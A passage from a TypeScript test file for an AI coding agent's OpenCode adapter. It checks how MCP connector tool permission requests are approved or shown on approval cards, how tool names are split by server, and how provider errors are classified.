    expect(action(permission, '*')).toBeUndefined();
    expect(action(permission, 'switch_*')).toBe('allow');
    expect(action(permission, 'atlassian_*')).toBeUndefined();
    expect(config.permission['*']).toBeUndefined();
    await adapter.sendTurn({ sessionId: 'switch-session', turnId: 't1', text: 'search' });
    session.push(sessionStatus(NATIVE, 'busy'));
    session.push(
      opencodeEvent('permission.asked', {
        id: 'per_1',
        sessionID: NATIVE,
        permission: 'atlassian_search',
        patterns: ['*'],
        metadata: {},
        always: [],
      })
    );
    session.push(sessionStatus(NATIVE, 'idle'));
    await recorder.waitFor('turn.completed', () => true, 1_000);
    expect(recorder.ofType('request.opened')).toHaveLength(0);
    expect(session.calls).toContainEqual({ method: 'replyPermission', args: ['per_1', 'once'] });
  });

  it("still types a connector's tools as MCP tool approvals", () => {
    expect(toRequestType('atlassian_search', ['switch', 'atlassian'])).toBe('mcp_tool_approval');
  });

  it('names the connector on the card it opens', async () => {
    const { adapter, session, recorder } = await setup('approval-required', {
      mcpServers: servers,
      connectorMcpServers: ['atlassian', 'gws'],
    });
    await adapter.sendTurn({ sessionId: 'switch-session', turnId: 't1', text: 'search' });
    session.push(sessionStatus(NATIVE, 'busy'));
    session.push(
      opencodeEvent('permission.asked', {
        id: 'per_1',
        sessionID: NATIVE,
        permission: 'atlassian_search',
        patterns: ['*'],
        metadata: {},
        always: ['*'],
      })
    );
    const opened = await recorder.waitFor('request.opened', () => true, 1_000);
    expect(opened).toMatchObject({ requestType: 'mcp_tool_approval', connector: 'atlassian' });
  });

  it('says which server wants to run which tool, with the input it will run', async () => {
    const { adapter, session, recorder } = await setup('approval-required', {
      mcpServers: servers,
      connectorMcpServers: ['atlassian', 'gws'],
    });
    await adapter.sendTurn({ sessionId: 'switch-session', turnId: 't1', text: 'comment' });
    session.push(sessionStatus(NATIVE, 'busy'));
    session.push(messageUpdated(NATIVE, 'msg1', 'assistant'));
    session.push(
      toolPart(NATIVE, 'msg1', 'c1', 'atlassian_addCommentToJiraIssue', {
        status: 'running',
        input: { issueIdOrKey: 'PROJ-1', commentBody: 'Shipped in 1.2.' },
        time: { start: 0 },
      })
    );
    session.push(
      opencodeEvent('permission.asked', {
        id: 'per_1',
        sessionID: NATIVE,
        permission: 'atlassian_addCommentToJiraIssue',
        patterns: ['*'],
        metadata: {},
        always: ['*'],
        tool: { messageID: 'msg1', callID: 'c1' },
      })
    );
    const opened = await recorder.waitFor('request.opened', () => true, 1_000);
    expect(opened).toMatchObject({
      title: 'atlassian wants to run addCommentToJiraIssue',
      detail: '{"issueIdOrKey":"PROJ-1","commentBody":"Shipped in 1.2."}',
    });
  });

  it('splits a tool name by the longest server it starts with', () => {
    expect(mcpToolOf('switch_echo_run', ['switch', 'switch_echo'])).toEqual({
      server: 'switch_echo',
      tool: 'run',
    });
    expect(mcpToolOf('bash', ['switch'])).toBeUndefined();
  });
});

it('names the failure from OpenCode’s error class and status', async () => {
  const { opencodeErrorKind } = await import('./opencode-adapter');
  expect(opencodeErrorKind({ name: 'ContextOverflowError', data: { message: 'x' } })).toBe(
    'too_large'
  );
  expect(opencodeErrorKind({ name: 'ProviderAuthError', data: { message: 'x' } })).toBe('auth');
  expect(opencodeErrorKind({ name: 'APIError', data: { message: 'x', statusCode: 529 } })).toBe(
    'overloaded'
  );
  expect(
    opencodeErrorKind({
      name: 'APIError',
      data: {
        message: 'Rate limited',
        statusCode: 429,
        responseBody: '{"type":"error","error":{"type":"rate_limit_error","message":"x"}}',
      },
    })
  ).toBe('rate_limited');
  // Zen answers a credits error with 401: the body's type, not the status, says what it is.
  expect(
    opencodeErrorKind({
      name: 'APIError',
      data: {
        message: 'Insufficient balance.',
        statusCode: 401,
        responseBody: '{"type":"error","error":{"type":"CreditsError","message":"x"}}',
      },
    })
  ).toBeNull();
});
